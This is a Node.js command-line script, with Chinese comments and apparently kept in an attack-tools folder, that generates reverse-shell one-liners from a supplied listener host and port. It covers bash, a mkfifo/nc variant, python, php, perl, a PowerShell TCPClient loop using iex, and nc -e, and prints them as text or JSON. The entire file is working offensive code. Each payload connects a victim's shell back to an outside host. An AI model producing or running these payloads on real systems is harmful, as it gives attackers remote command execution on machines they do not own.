#!/usr/bin/env node
// revshell_gen.mjs — 反弹 shell 一行命令生成（bash/python/php/perl/powershell）
// 用法: node tools/attacks/revshell_gen.mjs --host 10.0.0.5 --port 4444 [--json]
const args = process.argv.slice(2);
let host = "", port = 4444, jsonMode = false;
for (let i = 0; i < args.length; i += 1) {
  if (args[i] === "--host") host = args[++i] || "";
  else if (args[i] === "--port") port = Number(args[++i]) || port;
  else if (args[i] === "--json") jsonMode = true;
}
if (!host) {
  console.error("用法: node tools/attacks/revshell_gen.mjs --host <LHOST> --port <LPORT> [--json]");
  process.exit(2);
}
const payloads = {
  bash: `bash -i >& /dev/tcp/${host}/${port} 0>&1`,
  bash_alt: `rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ${host} ${port} > /tmp/f`,
  python: `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("${host}",${port}));dup2=lambda f,d:os.dup2(f.fileno(),d);dup2(s,0);dup2(s,1);dup2(s,2);subprocess.call(["/bin/sh","-i"])'`,
  php: `php -r '$sock=fsockopen("${host}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
  perl: `perl -e 'use Socket;$i="${host}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
  powershell: `$c=New-Object Net.Sockets.TCPClient("${host}",${port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+"PS "+(pwd).Path+"> ";$sb=([Text.Encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()`,
  ncat: `nc -e /bin/sh ${host} ${port}`,
};
const out = { host, port, payloads };
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  for (const [k, v] of Object.entries(payloads)) console.log(`# ${k}\n${v}\n`);
}
